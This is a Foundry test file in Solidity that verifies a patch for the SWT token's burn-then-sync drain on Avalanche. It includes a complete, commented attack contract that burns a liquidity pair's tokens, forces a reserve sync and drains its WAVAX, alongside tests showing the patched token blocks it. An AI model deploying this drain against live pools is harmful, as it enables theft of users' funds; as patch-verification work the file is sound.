// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SWT burn-then-sync drain (Avalanche, March 2025).
//
// SWT (0x3f27...28Aa) is a LayerZero OFT, verified on Snowtrace/Routescan as `MyOFT`, with
//
//     function burn(address account, uint256 value) external { _burn(account, value); }
//
// Anyone can burn anyone's SWT, including the SWT/WAVAX pair's. The patch
// (patch/src/contracts/MyOFT.sol) adds one line: burning another account's tokens spends
// the caller's allowance first, as OpenZeppelin's ERC20Burnable.burnFrom does.
//
//     if (account != _msgSender()) _spendAllowance(account, _msgSender(), value);
//
// patch/runtime/<SWT>.hex is that source compiled with the verified settings and the
// on-chain immutables carried over (patch/build-runtime.mjs); the tests etch it over SWT.
//
// Run offline: _shared/run_poc.sh 2025-03-unverified_3f27_exp -vv

address constant P_ATTACKER = 0x000000B2695002B00A7b8016f03c91284a22Ec05;
address constant P_SWT = 0x3f274117f86808D7682BB313Fa31a1583c5028Aa;
address constant P_PAIR = 0x823409261D7c74CcC63485f5488bDc25833Fc5CF;
address constant P_WAVAX = 0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7;

interface ISwtP {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
    function burn(address from, uint256 amount) external;
}

interface IWavaxP {
    function deposit() external payable;
    function withdraw(uint256) external;
    function transfer(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IPairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

/// OpenZeppelin v5 ERC20 error raised by _spendAllowance.
error ERC20InsufficientAllowance(address spender, uint256 allowance, uint256 needed);

/// The attack from test/unverified_3f27_exp.sol (BurnSyncExploit), unchanged apart from the
/// name, so it can run against both versions of SWT.
contract SwtBurnSyncAttack {
    ISwtP private constant swt = ISwtP(P_SWT);
    IWavaxP private constant wavax = IWavaxP(P_WAVAX);
    IPairP private constant pair = IPairP(P_PAIR);

    constructor() payable {
        require(tx.origin == P_ATTACKER, "b0");

        // step 1: convert the seed AVAX into pair input liquidity.
        wavax.deposit{value: msg.value}();
        wavax.transfer(P_PAIR, msg.value);

        // step 2: receive 10 SWT from the pair.
        uint256 swtAmount = 10 ether;
        pair.swap(swtAmount, 0, address(this), "");

        // step 3: burn the pair's SWT balance down to one unit and force reserve synchronization.
        uint256 pairSwtBalance = swt.balanceOf(P_PAIR);
        swt.burn(P_PAIR, pairSwtBalance - 1);
        pair.sync();

        // step 4: return the SWT and drain all but one wei of the pair's WAVAX balance.
        swt.transfer(P_PAIR, swtAmount);
        uint256 wavaxOut = wavax.balanceOf(P_PAIR) - 1;
        pair.swap(0, wavaxOut, address(this), "");

        // step 5: unwrap WAVAX and forward native AVAX to the deployer.
        wavax.withdraw(wavax.balanceOf(address(this)));
        require(address(this).balance > msg.value, "b1");
        selfdestruct(payable(msg.sender));
    }
}

contract SwtPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x3f274117f86808d7682bb313fa31a1583c5028aa.hex";
    uint256 constant SEED = 0.5 ether;
    // In this fork a plain `new` (as in test/unverified_3f27_exp.sol) fails with
    // CreateCollision, so the attack is deployed with CREATE2 and a fixed salt.
    bytes32 constant SALT = keccak256("swt-burn-sync");

    ISwtP constant swt = ISwtP(P_SWT);
    IWavaxP constant wavax = IWavaxP(P_WAVAX);
    IPairP constant pair = IPairP(P_PAIR);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8551", 58_875_928);
        vm.label(P_ATTACKER, "Attacker");
        vm.label(P_SWT, "SWT");
        vm.label(P_PAIR, "SWT/WAVAX Pair");
        vm.label(P_WAVAX, "WAVAX");
    }

    function _applyPatch() internal {
        vm.etch(P_SWT, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttack() internal {
        vm.deal(P_ATTACKER, SEED);
        vm.startPrank(P_ATTACKER, P_ATTACKER);
        new SwtBurnSyncAttack{salt: SALT, value: SEED}();
        vm.stopPrank();
    }

    /// Control: on the original SWT the attack burns the pair's SWT and drains its WAVAX.
    function test_vulnerable_burnSyncDrainsPair() public {
        uint256 pairWavaxBefore = wavax.balanceOf(P_PAIR);
        _deployAttack();
        uint256 pairWavaxAfter = wavax.balanceOf(P_PAIR);
        uint256 profit = P_ATTACKER.balance - SEED;

        emit log_named_decimal_uint("vulnerable: pair WAVAX before", pairWavaxBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WAVAX after", pairWavaxAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker profit (AVAX)", profit, 18);
        assertEq(pairWavaxAfter, 1, "pair drained to 1 wei");
        assertGt(profit, 0.39 ether);
    }

    /// Patched: the same attack reverts at swt.burn(pair, ...): the attack contract has no
    /// allowance from the pair. The pair keeps its SWT and WAVAX, the attacker keeps only the seed.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWavaxBefore = wavax.balanceOf(P_PAIR);
        uint256 pairSwtBefore = swt.balanceOf(P_PAIR);
        (uint112 r0Before, uint112 r1Before,) = pair.getReserves();
        uint256 supplyBefore = swt.totalSupply();

        vm.deal(P_ATTACKER, SEED);
        address attack =
            vm.computeCreate2Address(SALT, keccak256(type(SwtBurnSyncAttack).creationCode), P_ATTACKER);
        // After the 10 SWT swap the pair holds pairSwtBefore - 10 SWT; the burn asks for all but 1 wei.
        uint256 needed = pairSwtBefore - 10 ether - 1;
        vm.startPrank(P_ATTACKER, P_ATTACKER);
        vm.expectRevert(abi.encodeWithSelector(ERC20InsufficientAllowance.selector, attack, 0, needed));
        new SwtBurnSyncAttack{salt: SALT, value: SEED}();
        vm.stopPrank();

        (uint112 r0After, uint112 r1After,) = pair.getReserves();
        emit log_named_decimal_uint("patched: pair WAVAX after", wavax.balanceOf(P_PAIR), 18);
        emit log_named_decimal_uint("patched: pair SWT after", swt.balanceOf(P_PAIR), 18);
        emit log_named_decimal_uint("patched: attacker AVAX after", P_ATTACKER.balance, 18);
        assertEq(wavax.balanceOf(P_PAIR), pairWavaxBefore, "pair keeps its WAVAX");
        assertEq(swt.balanceOf(P_PAIR), pairSwtBefore, "pair keeps its SWT");
        assertEq(r0After, r0Before, "reserve0 unchanged");
        assertEq(r1After, r1Before, "reserve1 unchanged");
        assertEq(swt.totalSupply(), supplyBefore, "nothing burned");
        assertEq(P_ATTACKER.balance, SEED, "attacker only has the seed back");

        // A direct burn of the pair's balance fails too.
        vm.prank(makeAddr("mallory"));
        vm.expectRevert();
        swt.burn(P_PAIR, 1);
    }

    /// Patched: an honest buyer still swaps for SWT and can burn their own tokens without approval.
    function test_patched_holderBurnsOwnTokens() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);

        vm.startPrank(alice);
        wavax.deposit{value: 0.5 ether}();
        wavax.transfer(P_PAIR, 0.5 ether);
        pair.swap(10 ether, 0, alice, "");
        assertEq(swt.balanceOf(alice), 10 ether, "swap still delivers SWT");

        uint256 supplyBefore = swt.totalSupply();
        swt.burn(alice, 4 ether);
        vm.stopPrank();

        assertEq(swt.balanceOf(alice), 6 ether, "own burn works");
        assertEq(swt.totalSupply(), supplyBefore - 4 ether, "supply reduced");
    }

    /// Patched: burning someone else's tokens works only up to the allowance they granted.
    function test_patched_approvedSpenderBurnsWithinAllowance() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.deal(alice, 1 ether);

        vm.startPrank(alice);
        wavax.deposit{value: 0.5 ether}();
        wavax.transfer(P_PAIR, 0.5 ether);
        pair.swap(10 ether, 0, alice, "");
        swt.approve(bob, 3 ether);
        vm.stopPrank();

        vm.prank(bob);
        swt.burn(alice, 3 ether);
        assertEq(swt.balanceOf(alice), 7 ether, "spender burned 3 SWT");
        assertEq(swt.allowance(alice, bob), 0, "allowance spent");

        vm.prank(bob);
        vm.expectRevert(abi.encodeWithSelector(ERC20InsufficientAllowance.selector, bob, 0, 1));
        swt.burn(alice, 1);
        assertEq(swt.balanceOf(alice), 7 ether);
    }
}
